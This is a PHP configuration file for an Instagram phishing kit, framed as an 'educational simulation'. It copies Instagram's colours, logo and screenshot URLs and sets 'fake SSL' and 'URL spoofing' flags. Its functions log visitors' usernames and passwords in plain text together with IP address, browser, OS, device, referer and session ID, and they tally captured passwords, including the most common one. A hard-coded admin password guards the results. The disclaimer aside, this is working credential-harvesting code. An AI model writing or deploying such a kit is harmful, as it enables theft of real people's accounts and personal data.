<?php
/**
 * Instagram Phishing Simulation Configuration
 * FOR EDUCATIONAL PURPOSES ONLY
 * 
 * WARNING: This demonstrates real phishing techniques
 * Use only in controlled educational environments
 */

// ============================================
// ERROR HANDLING & SECURITY SETTINGS
// ============================================

// Disable ALL error reporting for production
error_reporting(0);
ini_set('display_errors', 0);
ini_set('display_startup_errors', 0);

// Enable error logging to file (for debugging only)
ini_set('log_errors', 1);
ini_set('error_log', __DIR__ . '/php_errors.log');

// Prevent session warnings
if (session_status() === PHP_SESSION_NONE) {
    // Set secure session cookie parameters BEFORE starting session
    session_set_cookie_params([
        'lifetime' => 86400, // 24 hours
        'path' => '/',
        'domain' => $_SERVER['HTTP_HOST'] ?? 'localhost',
        'secure' => isset($_SERVER['HTTPS']),
        'httponly' => true,
        'samesite' => 'Lax'
    ]);
    @session_start();
} else {
    // Session already started
}

// ============================================
// APPLICATION CONSTANTS
// ============================================

// Application Information
define('APP_NAME', 'Instagram Security Test');
define('APP_VERSION', '1.0.0');
define('APP_DESCRIPTION', 'Educational phishing simulation');
define('APP_AUTHOR', 'Security Education Team');

// File Paths
define('ROOT_PATH', __DIR__);
define('DATA_PATH', __DIR__ . '/data');
define('LOGS_PATH', __DIR__ . '/logs');

// Admin Configuration (PLAIN TEXT - for demo only)
define('ADMIN_USERNAME', 'admin');
define('ADMIN_PASSWORD', 'khan123'); // CHANGEME in production

// File Names
define('CREDENTIALS_FILE', __DIR__ . '/credentials.txt');
define('ACCESS_LOG_FILE', __DIR__ . '/access_log.txt');
define('VISITS_LOG_FILE', __DIR__ . '/visits.log');
define('ERROR_LOG_FILE', __DIR__ . '/php_errors.log');

// Instagram Simulation Settings
define('INSTAGRAM_FAKE_URL', 'https://instagram.com/accounts/login');
define('INSTAGRAM_FAKE_DOMAIN', 'instagram.com');
define('DEFAULT_TEST_EMAIL', 'test_user@example.com');
define('DEFAULT_TEST_USERNAME', 'instagram_user');

// Security Settings (for realism)
define('ENABLE_FAKE_SSL', true);
define('ENABLE_URL_SPOOFING', true);
define('ENABLE_LOADING_ANIMATION', true);
define('SIMULATE_NETWORK_DELAY', true);
define('NETWORK_DELAY_SECONDS', 2);

// ============================================
// INSTAGRAM BRANDING CONSTANTS
// ============================================

// Instagram Colors
define('INSTA_COLOR_PRIMARY', '#3897f0');
define('INSTA_COLOR_SECONDARY', '#262626');
define('INSTA_COLOR_BACKGROUND', '#fafafa');
define('INSTA_COLOR_BORDER', '#dbdbdb');
define('INSTA_COLOR_TEXT_PRIMARY', '#262626');
define('INSTA_COLOR_TEXT_SECONDARY', '#8e8e8e');
define('INSTA_COLOR_LINK', '#00376b');
define('INSTA_COLOR_ERROR', '#ed4956');
define('INSTA_COLOR_SUCCESS', '#1c7c16');

// Instagram Gradient Colors (for logo)
define('INSTA_GRADIENT_1', '#fdf497');
define('INSTA_GRADIENT_2', '#fd5949');
define('INSTA_GRADIENT_3', '#d6249f');
define('INSTA_GRADIENT_4', '#285AEB');

// Instagram Fonts
define('INSTA_FONT_FAMILY', "-apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif");
define('INSTA_FONT_MONO', "'Courier New', Courier, monospace");

// Instagram Assets
define('INSTA_LOGO_URL', 'https://static.cdninstagram.com/rsrc.php/v3/yI/r/VsNE-OHk_8a.png');
define('INSTA_APPSTORE_BADGE', 'https://www.instagram.com/static/images/appstore-install-badges/badge_ios_english-en.png/180ae7a0bcf7.png');
define('INSTA_PLAYSTORE_BADGE', 'https://www.instagram.com/static/images/appstore-install-badges/badge_android_english-en.png/e9cd846dc748.png');

// Instagram Screenshots (for phone mockup)
define('INSTA_SCREENSHOT_1', 'https://www.instagram.com/static/images/homepage/screenshots/screenshot1.png/fdfe239b7c9f.png');
define('INSTA_SCREENSHOT_2', 'https://www.instagram.com/static/images/homepage/screenshots/screenshot2.png/4d62acb667fb.png');
define('INSTA_SCREENSHOT_3', 'https://www.instagram.com/static/images/homepage/screenshots/screenshot3.png/94edb770accf.png');

// ============================================
// HELPER FUNCTIONS
// ============================================

/**
 * Get client IP address
 * @return string Client IP
 */
function get_client_ip() {
    $ip_keys = [
        'HTTP_CLIENT_IP',
        'HTTP_X_FORWARDED_FOR',
        'HTTP_X_FORWARDED',
        'HTTP_FORWARDED_FOR',
        'HTTP_FORWARDED',
        'REMOTE_ADDR'
    ];
    
    foreach ($ip_keys as $key) {
        if (isset($_SERVER[$key])) {
            $ip_list = explode(',', $_SERVER[$key]);
            foreach ($ip_list as $ip) {
                $ip = trim($ip);
                if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
                    return $ip;
                }
            }
        }
    }
    
    return $_SERVER['REMOTE_ADDR'] ?? '127.0.0.1';
}

/**
 * Get browser name from user agent
 * @param string $user_agent
 * @return string Browser name
 */
function get_browser_name($user_agent = null) {
    if ($user_agent === null) {
        $user_agent = $_SERVER['HTTP_USER_AGENT'] ?? '';
    }
    
    $browsers = [
        'Chrome' => 'Chrome',
        'Firefox' => 'Firefox',
        'Safari' => 'Safari',
        'Edge' => 'Edge|Edg',
        'Opera' => 'Opera|OPR',
        'Internet Explorer' => 'MSIE|Trident',
        'Brave' => 'Brave',
        'Vivaldi' => 'Vivaldi'
    ];
    
    foreach ($browsers as $name => $pattern) {
        if (preg_match("/$pattern/i", $user_agent)) {
            return $name;
        }
    }
    
    return 'Unknown Browser';
}

/**
 * Get operating system from user agent
 * @param string $user_agent
 * @return string OS name
 */
function get_operating_system($user_agent = null) {
    if ($user_agent === null) {
        $user_agent = $_SERVER['HTTP_USER_AGENT'] ?? '';
    }
    
    $os_patterns = [
        'Windows 10' => 'Windows NT 10',
        'Windows 8.1' => 'Windows NT 6.3',
        'Windows 8' => 'Windows NT 6.2',
        'Windows 7' => 'Windows NT 6.1',
        'Windows Vista' => 'Windows NT 6.0',
        'Windows XP' => 'Windows NT 5.1',
        'Mac OS X' => 'Mac OS X',
        'Linux' => 'Linux',
        'Android' => 'Android',
        'iOS' => 'iPhone|iPad|iPod',
        'Chrome OS' => 'CrOS'
    ];
    
    foreach ($os_patterns as $os => $pattern) {
        if (preg_match("/$pattern/i", $user_agent)) {
            return $os;
        }
    }
    
    return 'Unknown OS';
}

/**
 * Get device type from user agent
 * @param string $user_agent
 * @return string Device type
 */
function get_device_type($user_agent = null) {
    if ($user_agent === null) {
        $user_agent = $_SERVER['HTTP_USER_AGENT'] ?? '';
    }
    
    if (preg_match('/(tablet|ipad|playbook|silk)|(android(?!.*mobile))/i', $user_agent)) {
        return 'Tablet';
    }
    
    if (preg_match('/(mobile|iphone|android|blackberry|opera mini|opera mobi)/i', $user_agent)) {
        return 'Mobile';
    }
    
    return 'Desktop';
}

/**
 * Save captured credentials to file (PLAIN TEXT)
 * @param array $data Credential data
 * @return bool Success status
 */
function save_credentials($data) {
    $entry = "=================================\n";
    $entry .= "TIMESTAMP: " . date('Y-m-d H:i:s') . "\n";
    $entry .= "USERNAME: " . ($data['username'] ?? '') . "\n";
    $entry .= "PASSWORD: " . ($data['password'] ?? '') . "\n";
    $entry .= "IP_ADDRESS: " . ($data['ip'] ?? get_client_ip()) . "\n";
    $entry .= "USER_AGENT: " . ($data['user_agent'] ?? ($_SERVER['HTTP_USER_AGENT'] ?? '')) . "\n";
    $entry .= "BROWSER: " . get_browser_name($data['user_agent'] ?? null) . "\n";
    $entry .= "OS: " . get_operating_system($data['user_agent'] ?? null) . "\n";
    $entry .= "DEVICE: " . get_device_type($data['user_agent'] ?? null) . "\n";
    $entry .= "REFERER: " . ($_SERVER['HTTP_REFERER'] ?? 'Direct') . "\n";
    $entry .= "SESSION_ID: " . session_id() . "\n";
    $entry .= "=================================\n\n";
    
    return file_put_contents(CREDENTIALS_FILE, $entry, FILE_APPEND) !== false;
}

/**
 * Log access attempt
 * @param string $username Username attempted
 * @param string $action Action performed
 * @return bool Success status
 */
function log_access($username, $action = 'LOGIN_ATTEMPT') {
    $entry = date('Y-m-d H:i:s') . " | ";
    $entry .= "IP: " . get_client_ip() . " | ";
    $entry .= "USER: " . $username . " | ";
    $entry .= "ACTION: " . $action . " | ";
    $entry .= "USER_AGENT: " . substr($_SERVER['HTTP_USER_AGENT'] ?? '', 0, 100) . "\n";
    
    return file_put_contents(ACCESS_LOG_FILE, $entry, FILE_APPEND) !== false;
}

/**
 * Log page visit
 * @param string $page Page visited
 * @return bool Success status
 */
function log_visit($page = 'index') {
    $entry = date('Y-m-d H:i:s') . " | ";
    $entry .= "PAGE: " . $page . " | ";
    $entry .= "IP: " . get_client_ip() . " | ";
    $entry .= "SESSION: " . session_id() . " | ";
    $entry .= "REFERER: " . ($_SERVER['HTTP_REFERER'] ?? 'Direct') . "\n";
    
    return file_put_contents(VISITS_LOG_FILE, $entry, FILE_APPEND) !== false;
}

/**
 * Get statistics from credentials file
 * @return array Statistics
 */
function get_credentials_stats() {
    $stats = [
        'total' => 0,
        'today' => 0,
        'unique_ips' => [],
        'browsers' => [],
        'devices' => [],
        'passwords' => []
    ];
    
    if (!file_exists(CREDENTIALS_FILE)) {
        return $stats;
    }
    
    $content = file_get_contents(CREDENTIALS_FILE);
    $entries = explode("=================================", $content);
    
    $today = date('Y-m-d');
    
    foreach ($entries as $entry) {
        if (trim($entry) === '') continue;
        
        $stats['total']++;
        
        // Extract data using regex
        preg_match('/TIMESTAMP: (\d{4}-\d{2}-\d{2})/', $entry, $date_match);
        preg_match('/IP_ADDRESS: (.+)/', $entry, $ip_match);
        preg_match('/BROWSER: (.+)/', $entry, $browser_match);
        preg_match('/DEVICE: (.+)/', $entry, $device_match);
        preg_match('/PASSWORD: (.+)/', $entry, $password_match);
        
        // Check if today
        if (isset($date_match[1]) && $date_match[1] === $today) {
            $stats['today']++;
        }
        
        // Collect unique IPs
        if (isset($ip_match[1])) {
            $stats['unique_ips'][$ip_match[1]] = true;
        }
        
        // Collect browsers
        if (isset($browser_match[1])) {
            $browser = trim($browser_match[1]);
            $stats['browsers'][$browser] = ($stats['browsers'][$browser] ?? 0) + 1;
        }
        
        // Collect devices
        if (isset($device_match[1])) {
            $device = trim($device_match[1]);
            $stats['devices'][$device] = ($stats['devices'][$device] ?? 0) + 1;
        }
        
        // Collect passwords
        if (isset($password_match[1])) {
            $password = trim($password_match[1]);
            if ($password !== '') {
                $stats['passwords'][$password] = ($stats['passwords'][$password] ?? 0) + 1;
            }
        }
    }
    
    // Convert unique IPs count
    $stats['unique_ip_count'] = count($stats['unique_ips']);
    
    // Find most common browser
    arsort($stats['browsers']);
    $stats['most_common_browser'] = key($stats['browsers']) ?: 'None';
    
    // Find most common device
    arsort($stats['devices']);
    $stats['most_common_device'] = key($stats['devices']) ?: 'None';
    
    // Find most common password
    arsort($stats['passwords']);
    $stats['most_common_password'] = key($stats['passwords']) ?: 'None';
    
    return $stats;
}

/**
 * Clear all captured data
 * @return bool Success status
 */
function clear_all_data() {
    $files = [CREDENTIALS_FILE, ACCESS_LOG_FILE, VISITS_LOG_FILE];
    $success = true;
    
    foreach ($files as $file) {
        if (file_exists($file)) {
            if (file_put_contents($file, '') === false) {
                $success = false;
            }
        }
    }
    
    return $success;
}

/**
 * Check if admin credentials are correct
 * @param string $username
 * @param string $password
 * @return bool
 */
function verify_admin($username, $password) {
    return ($username === ADMIN_USERNAME && $password === ADMIN_PASSWORD);
}

/**
 * Get Instagram-style gradient CSS
 * @return string CSS gradient
 */
function get_instagram_gradient() {
    return 'background: radial-gradient(circle at 30% 107%, ' . 
           INSTA_GRADIENT_1 . ' 0%, ' . INSTA_GRADIENT_1 . ' 5%, ' .
           INSTA_GRADIENT_2 . ' 45%, ' . INSTA_GRADIENT_3 . ' 60%, ' .
           INSTA_GRADIENT_4 . ' 90%);';
}

/**
 * Simulate network delay if enabled
 */
function simulate_network_delay() {
    if (SIMULATE_NETWORK_DELAY && NETWORK_DELAY_SECONDS > 0) {
        sleep(NETWORK_DELAY_SECONDS);
    }
}

/**
 * Initialize session tracking
 */
function init_session_tracking() {
    if (!isset($_SESSION['session_started'])) {
        $_SESSION['session_started'] = time();
        $_SESSION['page_views'] = 0;
        $_SESSION['login_attempts'] = 0;
    }
    $_SESSION['page_views']++;
    
    // Log the visit
    $current_page = basename($_SERVER['PHP_SELF'] ?? 'index.php');
    log_visit($current_page);
}

/**
 * Sanitize input for display
 * @param string $input
 * @return string Sanitized input
 */
function sanitize_display($input) {
    return htmlspecialchars($input, ENT_QUOTES, 'UTF-8');
}

// ============================================
// INITIALIZATION
// ============================================

// Initialize session tracking
init_session_tracking();

// Create necessary directories if they don't exist
$directories = [DATA_PATH, LOGS_PATH];
foreach ($directories as $dir) {
    if (!is_dir($dir)) {
        @mkdir($dir, 0755, true);
    }
}

// Set file permissions (in case they don't exist)
$files = [CREDENTIALS_FILE, ACCESS_LOG_FILE, VISITS_LOG_FILE, ERROR_LOG_FILE];
foreach ($files as $file) {
    if (!file_exists($file)) {
        @file_put_contents($file, '');
        @chmod($file, 0666);
    }
}

// ============================================
// GLOBAL VARIABLES
// ============================================

// Current page information
$current_page = basename($_SERVER['PHP_SELF'] ?? 'index.php');
$is_login_page = ($current_page === 'login.php');
$is_admin_page = ($current_page === 'admin.php');
$is_process_page = ($current_page === 'process.php');

// User session information
$user_info = [
    'ip' => get_client_ip(),
    'browser' => get_browser_name(),
    'os' => get_operating_system(),
    'device' => get_device_type(),
    'session_id' => session_id(),
    'session_age' => isset($_SESSION['session_started']) ? time() - $_SESSION['session_started'] : 0
];

// Application statistics
$app_stats = get_credentials_stats();

// ============================================
// OUTPUT BUFFERING (for clean output)
// ============================================

ob_start(function($buffer) {
    // Remove any accidental whitespace
    $buffer = preg_replace('/>\s+</', '><', $buffer);
    
    // Add security headers
    header('X-Frame-Options: DENY');
    header('X-Content-Type-Options: nosniff');
    header('Referrer-Policy: strict-origin-when-cross-origin');
    
    return $buffer;
});

// ============================================
// DEBUG MODE (for development only)
// ============================================

// Uncomment for debugging (disables error suppression)
/*
error_reporting(E_ALL);
ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);
*/

?>